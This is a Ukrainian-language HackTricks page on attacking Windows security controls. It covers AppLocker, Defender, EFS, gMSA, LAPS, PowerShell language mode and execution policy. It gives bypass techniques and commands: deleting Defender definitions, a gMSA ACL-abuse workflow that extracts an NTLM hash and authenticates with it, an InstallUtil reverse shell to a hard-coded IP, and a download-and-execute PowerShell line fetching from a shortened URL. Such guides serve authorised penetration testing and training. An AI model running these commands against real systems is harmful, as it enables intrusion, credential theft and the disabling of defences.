# <span class="translation-source-anchor" id="windows-security-controls"></span>Засоби безпеки Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Політика AppLocker

Білий список програм — це перелік дозволених програм або виконуваних файлів, які можуть бути присутніми в системі та запускатися в ній. Його мета — захистити середовище від шкідливого програмного забезпечення та неавторизованих програм, що не відповідають конкретним потребам організації.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) — це **рішення Microsoft для внесення програм до білого списку** , яке дає системним адміністраторам змогу контролювати, **які програми та файли можуть запускати користувачі**. Воно забезпечує **детальний контроль** над виконуваними файлами, сценаріями, файлами інсталятора Windows, DLL-бібліотеками, пакетованими програмами та інсталяторами пакетованих програм.\
Організації часто **блокують cmd.exe і PowerShell.exe** та запис у певні каталоги, **але все це можна обійти**.

### <span class="translation-source-anchor" id="check"></span>Перевірка

Перевірте, які файли/розширення внесено до чорного/білого списку:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Цей шлях у реєстрі містить конфігурації та політики, застосовані AppLocker, і дає змогу переглянути поточний набір правил, чинних у системі:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Обхід

- Корисні **доступні для запису папки** для обходу політики AppLocker: якщо AppLocker дозволяє запускати будь-що в `C:\Windows\System32` або `C:\Windows`, є **доступні для запису папки** , які можна використати, щоб **обійти це обмеження**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Поширені **довірені** двійкові файли [**«LOLBAS»**](https://lolbas-project.github.io/) також можуть стати в пригоді для обходу AppLocker.
- **Недбало написані правила також можна обійти**
  - Наприклад, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, можна будь-де створити **папку з назвою `allowed`** , і її буде дозволено.
  - Організації також часто зосереджуються на **блокуванні виконуваного файла `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, але забувають про **інші** [**розташування виконуваних файлів PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), як-от `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` або `PowerShell_ISE.exe`.
- **Застосування правил для DLL вмикають украй рідко** через додаткове навантаження на систему та обсяг тестування, потрібного для гарантії, що нічого не зламається. Тому використання **DLL як бекдорів допоможе обійти AppLocker**.
- За допомогою [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) або [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) можна **виконувати код PowerShell** у будь-якому процесі й обходити AppLocker. Докладніше: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Зберігання облікових даних

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Диспетчер облікових записів безпеки (SAM)

Локальні облікові дані містяться в цьому файлі; паролі зберігаються у вигляді хешів.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Локальна підсистема безпеки (LSA) — LSASS

**Облікові дані** (хешовані) **зберігаються** у **пам’яті** цієї підсистеми для забезпечення єдиного входу (SSO).\
**LSA** керує локальною **політикою безпеки** (політикою паролів, дозволами користувачів тощо), **автентифікацією**, **токенами доступу** тощо.\
LSA **перевіряє** надані облікові дані у файлі **SAM** (для локального входу) і **взаємодіє** з **контролером домену** для автентифікації користувача домену.

**Облікові дані** **зберігаються** у **процесі LSASS**: квитки Kerberos, хеші NT і LM, паролі, які легко розшифрувати.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Секрети LSA

LSA може зберігати на диску деякі облікові дані:

- Пароль облікового запису комп’ютера в Active Directory (недоступний контролер домену).
- Паролі облікових записів служб Windows
- Паролі для запланованих завдань
- Інше (пароль програм IIS тощо)

### NTDS.dit

Це база даних Active Directory. Вона присутня лише на контролерах домену.

## <span class="translation-source-anchor" id="defender"></span>Захисник

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) — це антивірус, доступний у Windows 10 і Windows 11, а також у версіях Windows Server. Він **блокує** поширені інструменти пентестингу, як-от **`WinPEAS`**. Однак є способи **обійти ці засоби захисту**.

### <span class="translation-source-anchor" id="check-1"></span>Перевірка

Щоб перевірити **стан** **Defender** , можна виконати командлет PS **`Get-MpComputerStatus`** (перевірте значення **`RealTimeProtectionEnabled`** , щоб дізнатися, чи активний захист):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Щоб також переглянути його, можна виконати:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Шифрована файлова система (EFS)

EFS захищає файли за допомогою шифрування, використовуючи **симетричний ключ** , відомий як **ключ шифрування файлу (FEK)**. Цей ключ шифрується за допомогою **відкритого ключа** користувача та зберігається в **альтернативному потоці даних** $EFS зашифрованого файлу. Коли потрібно виконати дешифрування, відповідний **закритий ключ** цифрового сертифіката користувача використовується для дешифрування FEK із потоку $EFS. Докладнішу інформацію можна знайти [тут](https://en.wikipedia.org/wiki/Encrypting_File_System).

**Сценарії дешифрування без ініціації користувачем** включають:

- Коли файли або папки переміщуються до файлової системи, що не підтримує EFS, наприклад [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), їх автоматично розшифровують.
- Зашифровані файли, надіслані мережею за протоколом SMB/CIFS, розшифровуються перед передаванням.

Цей метод шифрування забезпечує власнику **прозорий доступ** до зашифрованих файлів. Однак проста зміна пароля власника та вхід у систему не дадуть змоги розшифрувати файли.

**Основні висновки**:

- EFS використовує симетричний FEK, зашифрований відкритим ключем користувача.
- Для розшифрування використовується приватний ключ користувача, щоб отримати доступ до FEK.
- Автоматичне розшифрування відбувається за певних умов, наприклад під час копіювання до FAT32 або передавання мережею.
- Власник має доступ до зашифрованих файлів без додаткових дій.

### <span class="translation-source-anchor" id="check-efs-info"></span>Перевірка інформації EFS

Перевірте, чи **користувач** **користувався** цією **службою** , перевіривши наявність цього шляху:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Перевірте, **хто** має **доступ** до файлу, за допомогою cipher /c \<file>\
Також можна скористатися командами `cipher /e` і `cipher /d` у папці, щоб **зашифрувати** та **розшифрувати** всі файли.

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Розшифрування файлів EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Під обліковим записом System

Для цього способу потрібно, щоб **користувач-жертва** **запустив** **процес** на хості. Якщо це так, за допомогою сеансу `meterpreter` можна видати себе за користувача, скопіювавши токен процесу цього користувача (`impersonate_token` з `incognito`). Або можна просто виконати `migrate` до процесу користувача.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Якщо відомий пароль користувача

У документації Mimikatz описано, як імпортувати сертифікат і матеріал приватного ключа користувача та розшифрувати файли, захищені EFS, якщо відомий пароль.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Керовані групові облікові записи служб (gMSA)

Корпорація Microsoft розробила **керовані групові облікові записи служб (gMSA)** , щоб спростити керування обліковими записами служб в ІТ-інфраструктурах. На відміну від традиційних облікових записів служб, для яких часто ввімкнено параметр «**Термін дії пароля не обмежено**», gMSA забезпечують безпечніше та зручніше керування:

- **Автоматичне керування паролями**: gMSA використовують складний пароль із 240 символів, який автоматично змінюється відповідно до політики домену або комп’ютера. Цим процесом керує служба розповсюдження ключів Microsoft (KDC), тому вручну оновлювати паролі не потрібно.
- **Підвищений рівень безпеки**: ці облікові записи не блокуються та не можуть використовуватися для інтерактивного входу, що підвищує їхню безпеку.
- **Підтримка кількох хостів**: gMSA можна спільно використовувати на кількох хостах, тому вони ідеально підходять для служб, що працюють на кількох серверах.
- **Підтримка запланованих завдань**: на відміну від керованих облікових записів служб, gMSA підтримують запуск запланованих завдань.
- **Спрощене керування SPN**: система автоматично оновлює ім’я суб’єкта-служби (SPN), коли змінюються дані sAMaccount комп’ютера або його DNS-ім’я, спрощуючи керування SPN.

Паролі gMSA зберігаються у властивості LDAP _**msDS-ManagedPassword**_ і автоматично скидаються контролерами домену (DC) кожні 30 днів. Цей пароль — зашифрований блок даних, відомий як [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), можуть отримати лише авторизовані адміністратори та сервери, на яких інстальовано gMSA, що забезпечує безпечне середовище. Щоб отримати доступ до цієї інформації, потрібне захищене з’єднання, наприклад LDAPS, або з’єднання має бути автентифіковане з використанням «Sealing & Secure».

![Переспрямування автентифікації NTLM для отримання пароля gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Ви можете прочитати цей пароль за допомогою [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Докладніше — в архівній оригінальній дослідницькій праці**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

У тій самій праці пояснюється, як **атака з переспрямуванням NTLM** може отримати **пароль gMSA** , якщо суб’єкт, автентифікацію якого переспрямовано, має право читати `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Зловживання ланцюжком ACL для читання керованого пароля gMSA (GenericAll -> ReadGMSAPassword)

У багатьох середовищах користувачі з низькими привілеями можуть отримати доступ до секретів gMSA без компрометації DC, використовуючи неправильно налаштовані ACL об’єктів:<sup>[[3]](#references)</sup>

- Групі, якою ви можете керувати (наприклад, через GenericAll/GenericWrite), надано право `ReadGMSAPassword` для об’єкта gMSA.
- Додавши себе до цієї групи, ви отримуєте право читати blob `msDS-ManagedPassword` облікового запису gMSA через LDAP і виводити придатні для використання облікові дані NTLM.

Типовий робочий процес:

1) Знайдіть шлях за допомогою BloodHound і позначте свої початкові суб’єкти як Owned. Шукайте такі зв’язки:
   - GroupA має GenericAll для GroupB; GroupB має ReadGMSAPassword для gMSA

2) Додайте себе до проміжної групи, якою керуєте (приклад із bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Прочитайте керований пароль gMSA через LDAP і отримайте хеш NTLM. NetExec автоматизує вилучення `msDS-ManagedPassword` і перетворення на NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Автентифікуйтеся як gMSA за допомогою хешу NTLM (відкритий текст пароля не потрібен). Якщо обліковий запис входить до Remote Management Users, WinRM працюватиме безпосередньо:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Для читання `msDS-ManagedPassword` через LDAP потрібне sealing (наприклад, LDAPS або sign+seal). Інструменти роблять це автоматично.
- Обліковим записам gMSA часто надають локальні права, наприклад WinRM; перевірте членство в групах (наприклад, Remote Management Users), щоб спланувати латеральне переміщення.
- Якщо вам потрібен лише blob, щоб самостійно обчислити NTLM, див. структуру MSDS-MANAGEDPASSWORD_BLOB.

Ще один шлях через ACL — надати право запису безпосередньо на об’єкт gMSA. `msDS-GroupMSAMembership` — це дескриптор безпеки, який визначає, яким суб’єктам дозволено отримувати керований пароль. Його GUID схеми — `888eedd6-ce04-df40-b462-b8a50e41ba38`. Точний ACE `WriteProperty` для цього атрибута, наданий групі, якою ви керуєте, може бути способом змінити список читачів; це не означає, що групу вже внесено до списку читачів. Перш ніж вважати цей шлях придатним до використання, перевірте повний DACL, заборонні та успадковані ACE, а також ефективні дозволи. Після додавання до групи також потрібно оновити маркер доступу або сеанс, перш ніж намагатися прочитати пароль.<sup>[[7]](#references)</sup>



## LAPS

**Local Administrator Password Solution (LAPS)**, яку можна завантажити з [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), дає змогу керувати паролями локальних облікових записів адміністратора. Ці паролі є **випадковими**, унікальними та **регулярно змінюються**; вони зберігаються централізовано в Active Directory. Доступ до цих паролів обмежується за допомогою ACL і надається лише авторизованим користувачам. За наявності достатніх дозволів можна читати паролі локальних адміністраторів.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Режим обмеженої мови PowerShell

[**Режим обмеженої мови**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) PowerShell **обмежує доступ до багатьох можливостей** , потрібних для ефективного використання PowerShell, зокрема блокує об’єкти COM, дозволяє використовувати лише схвалені типи .NET, робочі процеси на основі XAML, класи PowerShell тощо.

### <span class="translation-source-anchor" id="check-2"></span>**Перевірка**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Обхід

```bash
#Easy bypass
Powershell -version 2
```

У сучасних версіях Windows цей спосіб обходу вже не працює, але можна скористатися [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Щоб скомпілювати його, можливо, знадобиться**  **** _**Додати посилання**_ -> _Огляд_ ->_Огляд_ -> додати `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` і **змінити цільову платформу проєкту на .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Безпосередній обхід:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Зворотна оболонка:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Можна скористатися [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) або [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), щоб **виконати код Powershell** у будь-якому процесі й обійти обмежений режим. Докладніше: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Політика виконання PS

За замовчуванням для нього встановлено значення **restricted.** Основні способи обійти цю політику:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Більше інформації можна знайти [тут](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Інтерфейс постачальника підтримки безпеки (SSPI)

Це API, який можна використовувати для автентифікації користувачів.

SSPI вибирає відповідний протокол автентифікації для двох машин, що взаємодіють, надаючи перевагу Kerberos, якщо він доступний. Ці протоколи реалізуються постачальниками підтримки безпеки (SSP), які встановлюються у Windows як DLL-файли; обидва вузли мають підтримувати узгодженого постачальника.

### <span class="translation-source-anchor" id="main-ssps"></span>Основні SSP

- **Kerberos**: рекомендований варіант
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** і **NTLMv2**: з міркувань сумісності
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: вебсервери та LDAP, пароль у вигляді хешу MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL і TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: використовується для узгодження протоколу (Kerberos або NTLM; за замовчуванням — Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Під час узгодження може пропонуватися кілька методів або лише один.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — контроль облікових записів користувачів

[Контроль облікових записів користувачів (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) — це функція, яка вмикає **запит на підтвердження дій із підвищеними привілеями**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Ретрансляція для gMSA — cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai — 0xdf: gMSA через ланцюжок прав доступу до WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious — обхід AppLocker і режиму обмеженої мови PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI — 15 способів обійти політику виконання PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [інструкція ~ розшифрування файлів EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft — атрибут ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
